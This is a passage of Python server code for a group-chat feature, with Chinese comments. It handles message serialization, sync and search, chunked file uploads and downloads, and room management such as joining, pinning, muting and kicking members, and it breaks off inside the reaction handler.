    _CHAT_MSG_COLS = "SELECT id, username, text, kind, created_at, updated_at, deleted, reply_to, file_id, mentions FROM chat_messages "

    def _chat_serialize(self, conn, rows, me: str):
        """把消息行序列化为前端 JSON（含回复引用、表情回应、附件、@提及、撤回状态）。"""
        if not rows:
            return []
        ids = [r[0] for r in rows]
        ph = ",".join("?" * len(ids))
        usernames = {r[1] for r in rows if r[1]}
        avatars = {}
        if usernames:
            uph = ",".join("?" * len(usernames))
            for u in conn.execute(
                f"SELECT username, avatar FROM users WHERE username IN ({uph})", tuple(usernames)
            ):
                avatars[u[0]] = u[1] or ""
        # 回复引用目标（已撤回的引用只返回 deleted 标记）
        reply_ids = sorted({r[7] for r in rows if r[7]})
        replies = {}
        if reply_ids:
            rph = ",".join("?" * len(reply_ids))
            for t in conn.execute(
                f"SELECT id, username, text, kind, deleted, file_id FROM chat_messages WHERE id IN ({rph})",
                tuple(reply_ids),
            ):
                fname = ""
                if t[5]:
                    fr = conn.execute("SELECT name FROM chat_files WHERE id = ?", (t[5],)).fetchone()
                    if fr:
                        fname = fr[0]
                replies[t[0]] = {
                    "id": t[0], "username": t[1], "text": t[2] or "", "kind": t[3],
                    "deleted": bool(t[4]), "fileName": fname,
                }
        # 附件元数据
        file_ids = sorted({r[8] for r in rows if r[8]})
        files = {}
        if file_ids:
            fph = ",".join("?" * len(file_ids))
            for f in conn.execute(
                f"SELECT id, name, mime, size FROM chat_files WHERE id IN ({fph})", tuple(file_ids)
            ):
                files[f[0]] = {"id": f[0], "name": f[1], "mime": f[2], "size": f[3]}
        # 表情回应
        reacts = {}
        for re_row in conn.execute(
            f"SELECT message_id, emoji, username FROM chat_reactions WHERE message_id IN ({ph}) ORDER BY created_at ASC",
            tuple(ids),
        ):
            mid, emoji, uname = re_row
            em = reacts.setdefault(mid, {}).setdefault(emoji, {"count": 0, "mine": False, "users": []})
            em["count"] += 1
            em["users"].append(uname)
            if uname == me:
                em["mine"] = True
        out = []
        for r in rows:
            (mid, uname, text, kind, created_at, updated_at, deleted, reply_to, file_id, mentions) = r
            if deleted:
                out.append({
                    "id": mid, "username": uname, "kind": "deleted", "deleted": True,
                    "text": "", "createdAt": created_at, "updatedAt": updated_at or created_at,
                })
                continue
            try:
                ment = json.loads(mentions) if mentions else []
                if not isinstance(ment, list):
                    ment = []
            except Exception:
                ment = []
            reaction_list = [
                {"emoji": e, "count": v["count"], "mine": v["mine"], "users": v["users"]}
                for e, v in reacts.get(mid, {}).items()
            ]
            out.append({
                "id": mid, "username": uname, "avatar": avatars.get(uname, ""),
                "text": text, "kind": kind, "createdAt": created_at,
                "updatedAt": updated_at or created_at,
                "reply": replies.get(reply_to) if reply_to else None,
                "file": files.get(file_id) if file_id else None,
                "mentions": ment, "reactions": reaction_list,
            })
        return out

    def _chat_get_message(self, conn, mid: int, code: str, me: str):
        row = conn.execute(self._CHAT_MSG_COLS + "WHERE id = ? AND code = ?", (mid, code)).fetchone()
        return self._chat_serialize(conn, [row], me)[0] if row else None

    def _chat_delete_file(self, conn, file_id: int):
        """删除附件记录与磁盘文件（撤回消息 / 清空房间时调用）"""
        if not file_id:
            return
        row = conn.execute("SELECT stored FROM chat_files WHERE id = ?", (file_id,)).fetchone()
        conn.execute("DELETE FROM chat_files WHERE id = ?", (file_id,))
        if row:
            try:
                os.remove(os.path.join(UPLOAD_DIR, row[0]))
            except OSError:
                pass

    def _chat_update_last_read(self, conn, code: str, username: str, read_id: int):
        if read_id <= 0:
            return
        mx = conn.execute(
            "SELECT COALESCE(MAX(id), 0) FROM chat_messages WHERE code = ?", (code,)
        ).fetchone()[0]
        read_id = min(read_id, mx)
        conn.execute(
            "UPDATE chat_members SET last_read_id = ? WHERE code = ? AND username = ? AND last_read_id < ?",
            (read_id, code, username, read_id),
        )

    def _chat_is_muted(self, member, now: int) -> bool:
        mu = member["mutedUntil"] or 0
        return mu != 0 and (mu == -1 or mu > now)

    def _chat_reply_target(self, conn, code: str, reply_to: int) -> int:
        """校验回复目标：必须是本房间未撤回的非系统消息，否则忽略"""
        if not reply_to:
            return 0
        row = conn.execute(
            "SELECT kind, deleted FROM chat_messages WHERE id = ? AND code = ?", (reply_to, code)
        ).fetchone()
        if not row or row[1] or row[0] == "system":
            return 0
        return reply_to

    def _chat_mentions_json(self, conn, code: str, raw):
        """校验 @提及列表：只保留本房间成员的用户名，去重并限制数量"""
        if not isinstance(raw, list):
            return "[]"
        valid = []
        for name in raw[:20]:
            if not isinstance(name, str):
                continue
            name = name.strip()
            if name and name not in valid and self._chat_is_member(conn, code, name):
                valid.append(name)
        return json.dumps(valid, ensure_ascii=False)

    def _chat_insert_message(self, conn, code, username, text, kind, now,
                             reply_to=0, file_id=0, mentions="[]") -> int:
        cur = conn.execute(
            """INSERT INTO chat_messages
               (code, username, text, kind, created_at, updated_at, reply_to, file_id, mentions)
               VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)""",
            (code, username, text, kind, now, now, reply_to, file_id, mentions),
        )
        mid = cur.lastrowid
        conn.execute(
            """UPDATE chat_members SET last_seen = ?, last_read_id = CASE WHEN last_read_id < ? THEN ? ELSE last_read_id END
               WHERE code = ? AND username = ?""",
            (now, mid, mid, code, username),
        )
        return mid

    def _handle_chat_get(self, parsed):
        """聊天室 GET 接口：rooms / sync / history / search"""
        username = self._current_user()
        if not username:
            return self._send_json(401, {"error": "请先登录"})
        now = int(time.time())
        path = parsed.path
        qs = parse_qs(parsed.query)

        if path == "/api/chat/rooms":
            with sqlite3.connect(DB_PATH) as conn:
                avatar = conn.execute(
                    "SELECT avatar FROM users WHERE username = ?", (username,)
                ).fetchone()
                rows = conn.execute(
                    """
                    SELECT r.code, r.name, r.avatar, r.owner, r.created_at,
                           (SELECT COUNT(*) FROM chat_members c WHERE c.code = r.code) AS cnt,
                           (SELECT text FROM chat_messages g WHERE g.code = r.code AND g.deleted = 0 ORDER BY g.id DESC LIMIT 1) AS last_text,
                           (SELECT kind FROM chat_messages g WHERE g.code = r.code AND g.deleted = 0 ORDER BY g.id DESC LIMIT 1) AS last_kind,
                           (SELECT created_at FROM chat_messages g WHERE g.code = r.code AND g.deleted = 0 ORDER BY g.id DESC LIMIT 1) AS last_at,
                           (SELECT MAX(g.id) FROM chat_messages g WHERE g.code = r.code) AS last_id,
                           (SELECT COUNT(*) FROM chat_messages u
                              WHERE u.code = r.code AND u.deleted = 0 AND u.kind != 'system'
                                AND u.username != ?
                                AND u.id > COALESCE(m.last_read_id, 0)) AS unread
                    FROM chat_rooms r
                    JOIN chat_members m ON m.code = r.code AND m.username = ?
                    ORDER BY COALESCE(last_at, r.created_at) DESC, r.created_at DESC
                    """,
                    (username, username),
                ).fetchall()
            rooms = [
                {
                    "code": r[0], "name": r[1], "avatar": r[2], "owner": r[3],
                    "createdAt": r[4], "memberCount": r[5],
                    "lastText": (r[6] or ""), "lastKind": (r[7] or ""),
                    "lastAt": r[8] or 0, "lastId": r[9] or 0,
                    "unread": r[10] or 0,
                }
                for r in rows
            ]
            return self._send_json(200, {
                "ok": True, "username": username,
                "avatar": avatar[0] if avatar else "", "rooms": rooms,
            })

        if path == "/api/chat/sync":
            code = normalize_room_code((qs.get("code") or [""])[0])
            if not code:
                return self._send_json(400, {"error": "房间码格式不正确"})
            try:
                after = int((qs.get("after") or ["0"])[0])
                since = int((qs.get("since") or ["0"])[0])
                read = int((qs.get("read") or ["0"])[0])
            except ValueError:
                after = since = read = 0
            after, since, read = max(0, after), max(0, since), max(0, read)
            with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                member = self._chat_member(conn, code, username)
                if not member:
                    return self._send_json(403, {"error": "你不在该群聊中"})
                conn.execute(
                    "UPDATE chat_members SET last_seen = ? WHERE code = ? AND username = ?",
                    (now, code, username),
                )
                self._chat_update_last_read(conn, code, username, read)
                room = self._chat_room_dict(conn, code)
                if not room:
                    return self._send_json(404, {"error": "群聊不存在"})
                # 置顶消息（已撤回则自动取消置顶）
                pinned = None
                if room["pinId"]:
                    pinned = self._chat_get_message(conn, room["pinId"], code, username)
                    if not pinned or pinned.get("deleted"):
                        conn.execute("UPDATE chat_rooms SET pin_id = 0 WHERE code = ?", (code,))
                        room["pinId"] = 0
                        pinned = None
                members = self._chat_members_payload(conn, code, room["owner"], now)
                if after > 0:
                    msg_rows = conn.execute(
                        self._CHAT_MSG_COLS + "WHERE code = ? AND id > ? ORDER BY id ASC LIMIT 300",
                        (code, after),
                    ).fetchall()
                else:
                    msg_rows = conn.execute(
                        self._CHAT_MSG_COLS + "WHERE code = ? ORDER BY id DESC LIMIT 80",
                        (code,),
                    ).fetchall()
                    msg_rows = list(reversed(msg_rows))
                # 增量更新：上次同步之后被撤回 / 表情回应发生变化的旧消息
                # （id <= after 限定在客户端已见过的范围；新消息本身已在 messages 里）
                upd_rows = []
                if since > 0 and after > 0:
                    upd_rows = conn.execute(
                        self._CHAT_MSG_COLS + "WHERE code = ? AND updated_at >= ? AND id <= ? ORDER BY updated_at ASC, id ASC LIMIT 300",
                        (code, max(0, since - 3), after),
                    ).fetchall()
                conn.commit()
                me_avatar = ""
                for m in members:
                    if m["username"] == username:
                        me_avatar = m["avatar"]
                        break
                if not me_avatar:
                    r = conn.execute(
                        "SELECT avatar FROM users WHERE username = ?", (username,)
                    ).fetchone()
                    me_avatar = (r[0] or "") if r else ""
                messages = self._chat_serialize(conn, msg_rows, username)
                updates = self._chat_serialize(conn, upd_rows, username)
            return self._send_json(200, {
                "ok": True, "room": room, "pinned": pinned, "members": members,
                "messages": messages, "updates": updates,
                "me": {
                    "username": username, "avatar": me_avatar,
                    "isOwner": member["isOwner"], "isAdmin": member["isAdmin"],
                    "mutedUntil": member["mutedUntil"],
                },
                "serverTime": now,
            })

        if path == "/api/chat/history":
            code = normalize_room_code((qs.get("code") or [""])[0])
            if not code:
                return self._send_json(400, {"error": "房间码格式不正确"})
            try:
                before = int((qs.get("before") or ["0"])[0])
                limit = int((qs.get("limit") or ["30"])[0])
            except ValueError:
                return self._send_json(400, {"error": "参数错误"})
            limit = max(1, min(limit, 50))
            with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                if not self._chat_is_member(conn, code, username):
                    return self._send_json(403, {"error": "你不在该群聊中"})
                conn.execute(
                    "UPDATE chat_members SET last_seen = ? WHERE code = ? AND username = ?",
                    (now, code, username),
                )
                if before > 0:
                    rows = conn.execute(
                        self._CHAT_MSG_COLS + "WHERE code = ? AND id < ? ORDER BY id DESC LIMIT ?",
                        (code, before, limit),
                    ).fetchall()
                else:
                    rows = conn.execute(
                        self._CHAT_MSG_COLS + "WHERE code = ? ORDER BY id DESC LIMIT ?",
                        (code, limit),
                    ).fetchall()
                rows = list(reversed(rows))
                has_more = False
                if rows:
                    oldest = rows[0][0]
                    has_more = conn.execute(
                        "SELECT 1 FROM chat_messages WHERE code = ? AND id < ? LIMIT 1",
                        (code, oldest),
                    ).fetchone() is not None
                conn.commit()
                messages = self._chat_serialize(conn, rows, username)
            return self._send_json(200, {"ok": True, "messages": messages, "hasMore": has_more})

        if path == "/api/chat/search":
            code = normalize_room_code((qs.get("code") or [""])[0])
            q = (qs.get("q") or [""])[0].strip()
            if not code:
                return self._send_json(400, {"error": "房间码格式不正确"})
            if not (1 <= len(q) <= 50):
                return self._send_json(400, {"error": "搜索关键词需为 1-50 个字符"})
            pattern = "%" + like_escape(q) + "%"
            with sqlite3.connect(DB_PATH) as conn:
                if not self._chat_is_member(conn, code, username):
                    return self._send_json(403, {"error": "你不在该群聊中"})
                rows = conn.execute(
                    """SELECT m.id, m.username, m.text, m.kind, m.created_at, COALESCE(f.name, '')
                       FROM chat_messages m LEFT JOIN chat_files f ON f.id = m.file_id
                       WHERE m.code = ? AND m.deleted = 0 AND m.kind != 'system'
                         AND (m.text LIKE ? ESCAPE '\\' OR f.name LIKE ? ESCAPE '\\')
                       ORDER BY m.id DESC LIMIT 50""",
                    (code, pattern, pattern),
                ).fetchall()
            results = [
                {
                    "id": r[0], "username": r[1], "text": r[2], "kind": r[3],
                    "createdAt": r[4], "fileName": r[5] or "",
                }
                for r in rows
            ]
            return self._send_json(200, {"ok": True, "results": results})

        return self._send_json(404, {"error": "Not found"})

    def _handle_chat_file(self, parsed):
        """聊天附件下载 / 图片读取（GET /api/chat/file?id=，仅群成员可访问）"""
        username = self._current_user()
        if not username:
            return self._send_json(401, {"error": "请先登录"})
        qs = parse_qs(parsed.query)
        try:
            fid = int((qs.get("id") or ["0"])[0])
        except ValueError:
            fid = 0
        with sqlite3.connect(DB_PATH) as conn:
            f = conn.execute(
                "SELECT code, name, mime, stored FROM chat_files WHERE id = ?", (fid,)
            ).fetchone()
            if not f:
                return self._send_json(404, {"error": "文件不存在"})
            if not self._chat_is_member(conn, f[0], username):
                return self._send_json(403, {"error": "你不在该群聊中"})
        path = os.path.join(UPLOAD_DIR, f[3])
        if not os.path.isfile(path):
            return self._send_json(404, {"error": "文件已丢失"})
        size = os.path.getsize(path)
        mime = f[2] or "application/octet-stream"
        inline = mime in ("image/png", "image/jpeg", "image/gif", "image/webp")
        ctype = mime if inline else "application/octet-stream"
        disp = f"{'inline' if inline else 'attachment'}; filename*=UTF-8''{urlquote(f[1])}"
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(size))
        self.send_header("Content-Disposition", disp)
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Cache-Control", "private, max-age=600")
        self.end_headers()
        with open(path, "rb") as fp:
            while True:
                chunk = fp.read(65536)
                if not chunk:
                    break
                self.wfile.write(chunk)

    def _handle_chat_upload(self, path, username, data):
        """分片上传：init → chunk（多片）→ finish（落盘 + 发送图片/文件消息）"""
        now = int(time.time())
        if path == "/api/chat/upload/init":
            name = re.sub(r"[\r\n\t]+", " ", str(data.get("name", ""))).strip()
            name = os.path.basename(name.replace("\\", "/"))[:120] or "file"
            mime = re.sub(r"[^A-Za-z0-9.+/-]", "", str(data.get("mime", "")))[:100] or "application/octet-stream"
            try:
                size = int(data.get("size", 0))
            except (TypeError, ValueError):
                size = -1
            if size <= 0 or size > CHAT_MAX_UPLOAD:
                return self._send_json(400, {"error": "文件大小需在 1B ~ 10MB 之间"})
            uid = secrets.token_hex(16)
            with UPLOAD_LOCK:
                for k in [k for k, v in UPLOAD_SESSIONS.items() if now - v["created"] > 1800]:
                    del UPLOAD_SESSIONS[k]
                if len(UPLOAD_SESSIONS) > 200:
                    return self._send_json(429, {"error": "上传队列已满，请稍后再试"})
                UPLOAD_SESSIONS[uid] = {
                    "username": username, "name": name, "mime": mime, "size": size,
                    "buf": bytearray(), "index": 0, "created": now,
                }
            return self._send_json(200, {"ok": True, "uploadId": uid})

        if path == "/api/chat/upload/chunk":
            uid = str(data.get("uploadId", ""))
            try:
                index = int(data.get("index", -1))
            except (TypeError, ValueError):
                index = -1
            b64 = data.get("data")
            if not isinstance(b64, str):
                return self._send_json(400, {"error": "分片数据格式错误"})
            try:
                raw = base64.b64decode(b64, validate=True)
            except Exception:
                return self._send_json(400, {"error": "分片数据格式错误"})
            if len(raw) > CHAT_MAX_CHUNK:
                return self._send_json(400, {"error": "分片过大"})
            with UPLOAD_LOCK:
                s = UPLOAD_SESSIONS.get(uid)
                if not s or s["username"] != username:
                    return self._send_json(404, {"error": "上传会话不存在或已过期"})
                if index != s["index"]:
                    return self._send_json(400, {"error": "分片顺序错误"})
                if len(s["buf"]) + len(raw) > s["size"]:
                    return self._send_json(400, {"error": "文件大小超出声明"})
                s["buf"].extend(raw)
                s["index"] += 1
                received = len(s["buf"])
            return self._send_json(200, {"ok": True, "received": received})

        if path == "/api/chat/upload/finish":
            uid = str(data.get("uploadId", ""))
            with UPLOAD_LOCK:
                s = UPLOAD_SESSIONS.get(uid)
                if not s or s["username"] != username:
                    return self._send_json(404, {"error": "上传会话不存在或已过期"})
                if len(s["buf"]) != s["size"]:
                    return self._send_json(400, {"error": "文件尚未上传完整"})
                payload = bytes(s["buf"])
                meta = {"name": s["name"], "mime": s["mime"], "size": s["size"]}
                del UPLOAD_SESSIONS[uid]
            code = normalize_room_code(data.get("code", ""))
            if not code:
                return self._send_json(400, {"error": "房间码格式不正确"})
            text = str(data.get("text", "")).strip()
            if len(text) > CHAT_MAX_TEXT:
                return self._send_json(400, {"error": f"消息最长 {CHAT_MAX_TEXT} 字"})
            try:
                reply_to = int(data.get("replyTo") or 0)
            except (TypeError, ValueError):
                reply_to = 0
            os.makedirs(UPLOAD_DIR, exist_ok=True)
            stored = secrets.token_hex(16)
            fpath = os.path.join(UPLOAD_DIR, stored)
            wrote = False
            try:
                with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                    member = self._chat_member(conn, code, username)
                    if not member:
                        return self._send_json(403, {"error": "你不在该群聊中"})
                    if self._chat_is_muted(member, now):
                        return self._send_json(403, {"error": "你已被禁言，暂时不能发言", "mutedUntil": member["mutedUntil"]})
                    reply_to = self._chat_reply_target(conn, code, reply_to)
                    mentions = self._chat_mentions_json(conn, code, data.get("mentions") or [])
                    with open(fpath, "wb") as fp:
                        fp.write(payload)
                    wrote = True
                    cur = conn.execute(
                        """INSERT INTO chat_files (code, username, name, mime, size, stored, created_at)
                           VALUES (?, ?, ?, ?, ?, ?, ?)""",
                        (code, username, meta["name"], meta["mime"], meta["size"], stored, now),
                    )
                    file_id = cur.lastrowid
                    kind = "image" if meta["mime"].startswith("image/") else "file"
                    mid = self._chat_insert_message(
                        conn, code, username, text, kind, now,
                        reply_to=reply_to, file_id=file_id, mentions=mentions,
                    )
                    msg = self._chat_get_message(conn, mid, code, username)
                    conn.commit()
            finally:
                if not wrote:
                    try:
                        os.remove(fpath)
                    except OSError:
                        pass
            return self._send_json(200, {"ok": True, "message": msg})

        return self._send_json(404, {"error": "Not found"})

    def _handle_chat_post(self, path):
        """聊天室 POST 接口：me / join / leave / room / announce / pin / member /
        send / react / recall / upload/*"""
        username = self._current_user()
        if not username:
            return self._send_json(401, {"error": "请先登录"})
        data = self._read_json(max_len=CHAT_BODY_MAX)
        if not isinstance(data, dict):
            return self._send_json(400, {"error": "请求格式错误"})
        now = int(time.time())

        if path == "/api/chat/me":
            ok, avatar = normalize_avatar(data.get("avatar", ""))
            if not ok:
                return self._send_json(400, {"error": "头像格式不支持或图片过大"})
            with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                conn.execute(
                    "UPDATE users SET avatar = ? WHERE username = ?", (avatar, username)
                )
                conn.commit()
            return self._send_json(200, {"ok": True, "avatar": avatar})

        if path.startswith("/api/chat/upload/"):
            return self._handle_chat_upload(path, username, data)

        # 以下接口都需要房间码
        code = normalize_room_code(data.get("code", ""))
        if not code:
            return self._send_json(400, {"error": "房间码需为 4-12 位字母或数字"})

        if path == "/api/chat/join":
            with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                room = self._chat_room_dict(conn, code)
                if not room:
                    default_name = "群聊 " + code
                    conn.execute(
                        "INSERT INTO chat_rooms (code, name, avatar, owner, created_at) VALUES (?, ?, '💬', ?, ?)",
                        (code, default_name, username, now),
                    )
                    conn.execute(
                        "INSERT INTO chat_members (code, username, joined_at, last_seen) VALUES (?, ?, ?, ?)",
                        (code, username, now, now),
                    )
                    self._chat_system_msg(conn, code, username, f"{username} 创建了群聊", now)
                elif not self._chat_is_member(conn, code, username):
                    conn.execute(
                        "INSERT INTO chat_members (code, username, joined_at, last_seen) VALUES (?, ?, ?, ?)",
                        (code, username, now, now),
                    )
                    self._chat_system_msg(conn, code, username, f"{username} 加入了群聊", now)
                else:
                    conn.execute(
                        "UPDATE chat_members SET last_seen = ? WHERE code = ? AND username = ?",
                        (now, code, username),
                    )
                room = self._chat_room_dict(conn, code)
                conn.commit()
            return self._send_json(200, {"ok": True, "room": room})

        if path == "/api/chat/leave":
            with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                member = self._chat_member(conn, code, username)
                if not member:
                    return self._send_json(403, {"error": "你不在该群聊中"})
                room = self._chat_room_dict(conn, code)
                conn.execute(
                    "DELETE FROM chat_members WHERE code = ? AND username = ?", (code, username)
                )
                remain = conn.execute(
                    """SELECT username, is_admin FROM chat_members WHERE code = ?
                       ORDER BY joined_at ASC, username ASC""",
                    (code,),
                ).fetchall()
                if not remain:
                    # 最后一人离开：清掉房间、消息、表情回应与附件文件
                    files = conn.execute(
                        """SELECT f.id, f.stored FROM chat_files f
                           JOIN chat_messages g ON g.file_id = f.id WHERE g.code = ?""",
                        (code,),
                    ).fetchall()
                    for _, stored in files:
                        try:
                            os.remove(os.path.join(UPLOAD_DIR, stored))
                        except OSError:
                            pass
                    conn.execute("DELETE FROM chat_files WHERE code = ?", (code,))
                    conn.execute(
                        "DELETE FROM chat_reactions WHERE message_id IN (SELECT id FROM chat_messages WHERE code = ?)",
                        (code,),
                    )
                    conn.execute("DELETE FROM chat_messages WHERE code = ?", (code,))
                    conn.execute("DELETE FROM chat_rooms WHERE code = ?", (code,))
                else:
                    self._chat_system_msg(conn, code, username, f"{username} 退出了群聊", now)
                    if room and room["owner"] == username:
                        # 群主离开：优先移交给最早加入的管理员，其次是普通成员
                        heirs = [r[0] for r in remain if r[1]] or [r[0] for r in remain]
                        new_owner = heirs[0]
                        conn.execute(
                            "UPDATE chat_rooms SET owner = ? WHERE code = ? AND owner = ?",
                            (new_owner, code, username),
                        )
                        conn.execute(
                            "UPDATE chat_members SET is_admin = 0 WHERE code = ? AND username = ?",
                            (code, new_owner),
                        )
                        self._chat_system_msg(conn, code, new_owner, f"{new_owner} 成为新群主", now)
                conn.commit()
            return self._send_json(200, {"ok": True})

        if path == "/api/chat/room":
            with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                if not self._chat_is_member(conn, code, username):
                    return self._send_json(403, {"error": "你不在该群聊中"})
                if not self._chat_can_manage(conn, code, username):
                    return self._send_json(403, {"error": "只有群主或管理员可以修改群资料"})
                room = self._chat_room_dict(conn, code)
                if not room:
                    return self._send_json(404, {"error": "群聊不存在"})
                changed = []
                if "name" in data:
                    name = re.sub(r"[\r\n\t]+", " ", str(data.get("name", "")).strip())
                    if not (1 <= len(name) <= CHAT_MAX_NAME):
                        return self._send_json(400, {"error": f"群名需为 1-{CHAT_MAX_NAME} 个字符"})
                    if name != room["name"]:
                        conn.execute("UPDATE chat_rooms SET name = ? WHERE code = ?", (name, code))
                        self._chat_system_msg(conn, code, username, f"{username} 将群名修改为「{name}」", now)
                        changed.append("name")
                if "avatar" in data:
                    ok, avatar = normalize_avatar(data.get("avatar", ""))
                    if not ok:
                        return self._send_json(400, {"error": "头像格式不支持或图片过大"})
                    if avatar == "":
                        avatar = "💬"
                    if avatar != room["avatar"]:
                        conn.execute("UPDATE chat_rooms SET avatar = ? WHERE code = ?", (avatar, code))
                        self._chat_system_msg(conn, code, username, f"{username} 更换了群头像", now)
                        changed.append("avatar")
                room = self._chat_room_dict(conn, code)
                conn.commit()
            return self._send_json(200, {"ok": True, "room": room, "changed": changed})

        if path == "/api/chat/announce":
            text = str(data.get("text", "")).strip()
            if len(text) > CHAT_MAX_ANNOUNCEMENT:
                return self._send_json(400, {"error": f"群公告最长 {CHAT_MAX_ANNOUNCEMENT} 字"})
            with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                if not self._chat_is_member(conn, code, username):
                    return self._send_json(403, {"error": "你不在该群聊中"})
                if not self._chat_can_manage(conn, code, username):
                    return self._send_json(403, {"error": "只有群主或管理员可以发布群公告"})
                conn.execute(
                    "UPDATE chat_rooms SET announcement = ?, announcement_by = ?, announcement_at = ? WHERE code = ?",
                    (text, username, now, code),
                )
                if text:
                    self._chat_system_msg(conn, code, username, f"{username} 更新了群公告", now)
                else:
                    self._chat_system_msg(conn, code, username, f"{username} 清空了群公告", now)
                room = self._chat_room_dict(conn, code)
                conn.commit()
            return self._send_json(200, {"ok": True, "room": room})

        if path == "/api/chat/pin":
            try:
                mid = int(data.get("messageId") or 0)
            except (TypeError, ValueError):
                mid = -1
            if mid < 0:
                return self._send_json(400, {"error": "参数错误"})
            with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                if not self._chat_is_member(conn, code, username):
                    return self._send_json(403, {"error": "你不在该群聊中"})
                if not self._chat_can_manage(conn, code, username):
                    return self._send_json(403, {"error": "只有群主或管理员可以置顶消息"})
                room = self._chat_room_dict(conn, code)
                if not room:
                    return self._send_json(404, {"error": "群聊不存在"})
                if mid == 0:
                    if room["pinId"]:
                        conn.execute("UPDATE chat_rooms SET pin_id = 0 WHERE code = ?", (code,))
                        self._chat_system_msg(conn, code, username, f"{username} 取消了置顶", now)
                else:
                    row = conn.execute(
                        "SELECT kind, deleted FROM chat_messages WHERE id = ? AND code = ?", (mid, code)
                    ).fetchone()
                    if not row or row[1]:
                        return self._send_json(404, {"error": "消息不存在或已撤回"})
                    if row[0] == "system":
                        return self._send_json(400, {"error": "系统消息不能置顶"})
                    conn.execute("UPDATE chat_rooms SET pin_id = ? WHERE code = ?", (mid, code))
                    self._chat_system_msg(conn, code, username, f"{username} 置顶了一条消息", now)
                room = self._chat_room_dict(conn, code)
                pinned = self._chat_get_message(conn, room["pinId"], code, username) if room["pinId"] else None
                conn.commit()
            return self._send_json(200, {"ok": True, "room": room, "pinned": pinned})

        if path == "/api/chat/member":
            action = str(data.get("action", ""))
            target = str(data.get("target", "")).strip()
            if not target:
                return self._send_json(400, {"error": "缺少目标成员"})
            with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                me_m = self._chat_member(conn, code, username)
                if not me_m:
                    return self._send_json(403, {"error": "你不在该群聊中"})
                t_m = self._chat_member(conn, code, target)
                if not t_m:
                    return self._send_json(404, {"error": "该成员不在群聊中"})
                if target == me_m["owner"]:
                    return self._send_json(403, {"error": "不能对群主执行此操作"})
                if action in ("promote", "demote"):
                    if not me_m["isOwner"]:
                        return self._send_json(403, {"error": "只有群主可以设置管理员"})
                    if target == username:
                        return self._send_json(400, {"error": "不能对自己操作"})
                    if action == "promote":
                        conn.execute(
                            "UPDATE chat_members SET is_admin = 1 WHERE code = ? AND username = ?",
                            (code, target),
                        )
                        self._chat_system_msg(conn, code, username, f"{username} 将 {target} 设为管理员", now)
                    else:
                        conn.execute(
                            "UPDATE chat_members SET is_admin = 0 WHERE code = ? AND username = ?",
                            (code, target),
                        )
                        self._chat_system_msg(conn, code, username, f"{username} 取消了 {target} 的管理员身份", now)
                elif action in ("mute", "kick"):
                    allowed = me_m["isOwner"] or (me_m["isAdmin"] and not t_m["isAdmin"])
                    if not allowed:
                        return self._send_json(403, {"error": "没有权限操作该成员"})
                    if action == "mute":
                        try:
                            seconds = int(data.get("seconds"))
                        except (TypeError, ValueError):
                            return self._send_json(400, {"error": "禁言时长参数错误"})
                        if seconds == 0:
                            conn.execute(
                                "UPDATE chat_members SET muted_until = 0 WHERE code = ? AND username = ?",
                                (code, target),
                            )
                            self._chat_system_msg(conn, code, username, f"{username} 解除了 {target} 的禁言", now)
                        elif seconds == -1 or 1 <= seconds <= 365 * 86400:
                            new_until = -1 if seconds == -1 else now + seconds
                            conn.execute(
                                "UPDATE chat_members SET muted_until = ? WHERE code = ? AND username = ?",
                                (new_until, code, target),
                            )
                            if seconds == -1:
                                label = "永久"
                            elif seconds >= 86400:
                                label = f"{seconds // 86400} 天"
                            elif seconds >= 3600:
                                label = f"{seconds // 3600} 小时"
                            else:
                                label = f"{max(1, seconds // 60)} 分钟"
                            self._chat_system_msg(conn, code, username, f"{username} 将 {target} 禁言 {label}", now)
                        else:
                            return self._send_json(400, {"error": "禁言时长参数错误"})
                    else:
                        conn.execute(
                            "DELETE FROM chat_members WHERE code = ? AND username = ?", (code, target)
                        )
                        self._chat_system_msg(conn, code, username, f"{username} 将 {target} 移出了群聊", now)
                else:
                    return self._send_json(400, {"error": "未知操作"})
                conn.commit()
            return self._send_json(200, {"ok": True})

        if path == "/api/chat/send":
            text = str(data.get("text", "")).strip()
            try:
                file_id = int(data.get("fileId") or 0)
                reply_to = int(data.get("replyTo") or 0)
            except (TypeError, ValueError):
                return self._send_json(400, {"error": "参数错误"})
            with DB_LOCK, sqlite3.connect(DB_PATH) as conn:
                member = self._chat_member(conn, code, username)
                if not member:
                    return self._send_json(403, {"error": "你不在该群聊中"})
                if self._chat_is_muted(member, now):
                    return self._send_json(403, {"error": "你已被禁言，暂时不能发言", "mutedUntil": member["mutedUntil"]})
                if file_id:
                    # 兼容：先上传后发送（正常走 upload/finish 一步到位）
                    f = conn.execute(
                        "SELECT id FROM chat_files WHERE id = ? AND code = ? AND username = ?",
                        (file_id, code, username),
                    ).fetchone()
                    if not f:
                        return self._send_json(400, {"error": "附件不存在"})
                    if conn.execute("SELECT 1 FROM chat_messages WHERE file_id = ?", (file_id,)).fetchone():
                        return self._send_json(400, {"error": "该附件已发送过"})
                    if len(text) > CHAT_MAX_TEXT:
                        return self._send_json(400, {"error": f"消息最长 {CHAT_MAX_TEXT} 字"})
                    frow = conn.execute("SELECT mime FROM chat_files WHERE id = ?", (file_id,)).fetchone()
                    kind = "image" if (frow and frow[0].startswith("image/")) else "file"
                else:
                    if not text:
                        return self._send_json(400, {"error": "消息不能为空"})
                    if len(text) > CHAT_MAX_TEXT:
                        return self._send_json(400, {"error": f"消息最长 {CHAT_MAX_TEXT} 字"})
                    kind = "text"
                reply_to = self._chat_reply_target(conn, code, reply_to)
                mentions = self._chat_mentions_json(conn, code, data.get("mentions") or [])
                mid = self._chat_insert_message(
                    conn, code, username, text, kind, now,
                    reply_to=reply_to, file_id=file_id, mentions=mentions,
                )
                msg = self._chat_get_message(conn, mid, code, username)
                conn.commit()
            return self._send_json(200, {"ok": True, "message": msg})

        if path == "/api/chat/react":
            try:
                mid = int(data.get("messageId") or 0)
            except (TypeError, ValueError):
                mid = 0
